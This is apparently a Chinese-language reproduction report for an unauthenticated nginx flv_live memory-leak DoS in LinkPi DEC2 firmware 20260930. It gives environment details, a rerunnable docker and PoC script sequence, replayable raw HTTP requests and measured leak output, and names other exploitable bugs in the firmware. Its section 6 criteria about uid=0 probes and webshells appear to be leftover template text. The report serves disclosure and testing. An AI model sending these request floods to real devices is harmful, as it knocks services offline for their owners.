# VULN-flvlive-stream-leak-dos —— LinkPi DEC2 20260930 nginx `flv_live` 未认证远程内存泄漏（每条唯一 `stream=` 请求泄漏一个 `ngx_rtmp_live_stream_t`，只增不减，最终 OOM DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi DEC2（SigmaStar SS626V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:02c42169faee0cf14dd217db666db8f2e8b6b6e2dcc14e35d446c5c828aba6b0`）
- 组件：nginx 1.22.1 + nginx-http-flv-module 1.2.4，`location /flv`（`flv_live on`）+ rtmp `application live`
- 根因：
  - `flv_live` 对每个新的 `stream=` 名向 rtmp 的 `lacf->streams[]` 插入 `ngx_rtmp_live_stream_t` 节点，但连接关闭后不回收（无删除路径）。
  - 未认证请求即可触发；名字唯一则条目线性增长，内存只增不减。
- 触发：大量未认证 `GET /flv?port=1935&app=live&stream=<唯一名>` 请求（带 Host 头，HTTP/1.1）；每条唯一 stream 使 `/stat` 的 `<stream>` 计数 +1 且连接关闭后不回退。
- 可观察现象（实测）：
  - 对照：100 次同名 stream 只产生 1 条；再次 100 次同名仍为 1 条。
  - 泄漏 A：200 个唯一名 → `<stream>` 1 → 201，立即与 0.5s 后均 201；再 200 个 → 401（线性）。
  - worker VmRSS 6472 kB → 6616 kB（+144 kB，400 个唯一名）；nginx 仍可服务（`/dashboard.php` 302）。
- 证据：`evidence/VULN-flvlive-stream-leak-dos.pcap`（6024 帧，sha256 `2f6f935173a82936f01b46b23571954827ef8b32686c8a9d1d2d6d563336a526`）、`poc/VULN-flvlive-stream-leak-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 请求必须命中 80 端口 `location /flv`，带 `port=1935`（匹配 `/usr/nginx/conf/rtmp.conf` 的 `listen 1935`）和 `app=live`（已配置的 application）；有 Host 头（无 Host 的 HTTP/1.0 会先触发另一条已交付的空指针崩溃 `VULN-flvlive-null-deref-dos`）。
- 名字必须是「新」的 `stream=` 值才会增长；重复名字复用已有节点。
- 每个请求泄漏量固定（一个 `ngx_rtmp_live_stream_t` 结构体 + pool 块，实测约 0.38–0.76 kB/请求）。结论是「可持续累积」而非「一次请求即崩溃」：实验台未把内存耗尽，OOM 为由此推出的影响。
- 观察通道在容器内（非公网可观测）：固件 `nginx.conf` 另有 `listen 8888` 的 `location /stat { rtmp_stat all; }`（127.0.0.1，未发布到宿主）；攻击者侧不需要该通道（触发只走 80 端口）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-dec2-20260930.zip`（223,038,475 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS626/rootfs/rootfs-dec2-20260930.zip`；
  需经代理下载）
  - zip sha256：`41dff0f6df8babbb1bc5496e0eb0726ddb6238a581df506d90f3d18abdcf144f`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    3765 chunks，485,884,056 字节）sha256：`456b1eefb89f55c83375412e3d673191291a3ca053b14c7fc4526833764c8122`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB / 1,048,576,000 字节，
    sha256 `e0b7d626cf2b78b95e4d623a7b6632955ad7a22b83de32dcfef1a5b60595628c`）→ `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。macOS 上 debugfs rdump 对 `var/run/crond.reboot`（ext4 里 mode 000）报 xattr 权限错误，
    该运行时空标记文件 `chmod 644` 后进镜像（唯一的 rootfs 树权限改动，非厂商二进制/配置）。
  - Web 文件核对：`/link/webflex`（499 个文件）与同批 ENC2V2（SS528V100）20260930、ENC4S 20260930 逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/usr/nginx/conf` 的共享文件与 ENC2V2（SS528V100）逐字节一致（DEC2 少 ENC2V2 才有的厂商残留
    `.nginx_dev.conf.swp` 与两个 `.default` 副本）。`/link/shell` 与 ENC2V2（SS528V100）几乎一致，
    差异为：DEC2 无 `cron.sh`、无 `.fusb.sh.swp`，`init/chip.sh` 换成 SS626V100 的初始化序列
    （`./load626v100 -i` 与 DEC2 的 bspmm）。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-dec2:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:02c42169faee0cf14dd217db666db8f2e8b6b6e2dcc14e35d446c5c828aba6b0`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64，动态链接**（glibc **2.31**，
    `/lib/ld-linux-aarch64.so.1`）。厂商 nginx / php-fpm / NetManager / Monitor 都是动态链接的 aarch64 二进制，
    在 arm64 宿主内核上**直接原生运行**（无需 qemu-aarch64-static；镜像里仍带了 qemu-aarch64-static 作为
    entry.sh 的回退路径，本机未触发）。这与同批 ENC2V2（SS528V100）的静态自解包二进制必须走 qemu 不同，
    也因此 nginx 进程 `comm` 是 `nginx`（不是 qemu-*-static）。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP **7.3.29**，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与其他 LinkPi 20260930 固件的差异**（迁移对照用，对比同批 ENC2V2 SS528V100 与 ENC1）：
  1. 芯片 **SigmaStar SS626V100**（本批首个该芯片机型；ENC2V2 SS528V100 / ENC4S SS524V100 为同家族其它芯片），
     **ARM aarch64**（glibc 2.31）；
  2. `/link/webflex`（499 个文件）与 `/usr/nginx/conf` 的共享文件与同批 ENC2V2（SS528V100）逐字节一致
     → Web 层根因原样存在；
  3. **BusyBox v1.32.1**（2024-01-29 11:27:06 CST，md5 `e4381e960900d8661b575b79f58bb9f6`；ENC2V2 为 v1.31.1）；
  4. **PHP 7.3.29**（ENC2V2 为 8.0.28）→ `VULN-lph-login-typejuggling-auth-bypass` 在此版本上仍可达（见该条报告）；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS626V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PTZ、PortCtrl、Scriptor、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）——比 ENC2V2 少 TFT、gdb；
  7. `/etc/group`：`root::0:`、`audio:x:0:audio`（两个条目的 gid 都是 0）→ 厂商 `/bin/busybox id`
     输出 `uid=0(root) gid=0(root) groups=0(root)`，而实验室用的静态 `/hostbin/busybox id` 解析出
     `uid=0(root) gid=0(audio) groups=0(audio)`（同机两种解析并存；gid 都是 0）；
  8. `service.json` 同批一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`DEC2`，model=`DEC2`，chip=`SS626V100`，`gpio.type`=sysfs、`gpio.name`=`gpio1_2`、
     `gpio.mux`=`bspmm 0x0102F0028 0x1210`、`gpio.index`=`10`；`interfaceV` 为空（解码器，无视频采集输入）；
     capability 声明 `decode.channels=32`、`maxInput=4K30`、`maxOutput=4K60`。
- **与真实设备的差异**：设备内核/驱动/视频解码未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_dec2_20260930 linkpi-dec2:20260930
PORT=$(docker port linkpi_dec2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-flvlive-stream-leak-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-flvlive-stream-leak-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| # | 请求（共 602 个，全部带 `X-Repro-Nonce`） | 说明 |
|---|---|---|
| — | `GET /flv` | 600 次 |
| — | `GET /dashboard.php` | 2 次 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302（nginx 存活）

```http
GET /dashboard.php HTTP/1.1
Host: 192.168.1.20
Connection: close
X-Repro-Nonce: RV-2c0698872600961eec01d761
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=4449bffc6e5e6f9b9ec69ebaf6a21127; path=/
Location: /login.php
```

### 第 2 步：对照：100 次同名的 `/flv` 请求（`stream=leakctl_<tag>`）→ `<stream>` 计数只 +1

```http
GET /flv?port=1935&app=live&stream=leakctl_449d741b HTTP/1.1
Host: 192.168.1.20
X-Repro-Nonce: RV-2c0698872600961eec01d761
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

### 第 3 步：触发：200 次唯一 stream 名（`stream=leak_<tag>_a000` …）→ `<stream>` 计数 +200 且不回落；再 200 次 `leak_<tag>_b…` 再 +200

```http
GET /flv?port=1935&app=live&stream=leak_449d741b_a002 HTTP/1.1
Host: 192.168.1.20
X-Repro-Nonce: RV-2c0698872600961eec01d761
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：该请求没有 HTTP 响应体：`/flv` 进入 `ngx_rtmp_live_play` 后保持长连接，PoC 等 0.08 s 即断开；泄漏发生在服务端 `lacf->pool`（每次唯一 stream 名分配一个 `ngx_rtmp_live_stream_t`）。计数/内存观察走容器内 `127.0.0.1:8888/stat` 与 `/proc/<pid>/status`（见正文与 §5）。

## 5. 判定依据（证据）

- `evidence/VULN-flvlive-stream-leak-dos.pcap`：**6024 帧**；sha256 `2f6f935173a82936f01b46b23571954827ef8b32686c8a9d1d2d6d563336a526`
- nonce：`RV-2c0698872600961eec01d761`（MANIFEST 同名；PCAP 原始字节出现 **602** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57986`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: GET /dashboard.php -> 302 (nginx alive): status_line='HTTP/1.1 302 Found'` |
| PASS | `control: 100 x /flv with one SAME stream name -> <stream> count +1: streams 0 -> 1 (expect 1)` |
| PASS | `control: 100 x /flv with the SAME name again -> <stream> count unchanged: streams 1 -> 1 (expect 1)` |
| PASS | `leak A: 200 x /flv with 200 unique stream names -> <stream> count +200: streams 1 -> 201 (expect 201)` |
| PASS | `leak A: entries remain after every connection is closed: streams 201 (immediately) -> 201 (0.5s later)` |
| PASS | `leak B: 200 more unique names -> <stream> count +200 again (linear): streams 201 -> 401 (expect 401)` |
| PASS | `worker VmRSS grew after 400 unique-name requests (leaked objects): rss 6472 kB -> 6616 kB (delta 144 kB)` |
| PASS | `after leak: GET /dashboard.php -> 302 (nginx still serving): status_line='HTTP/1.1 302 Found'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 在容器内把内存真正耗尽（OOM）。
- `/stat` 之外的观察面。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-flvlive-stream-leak-dos.md`
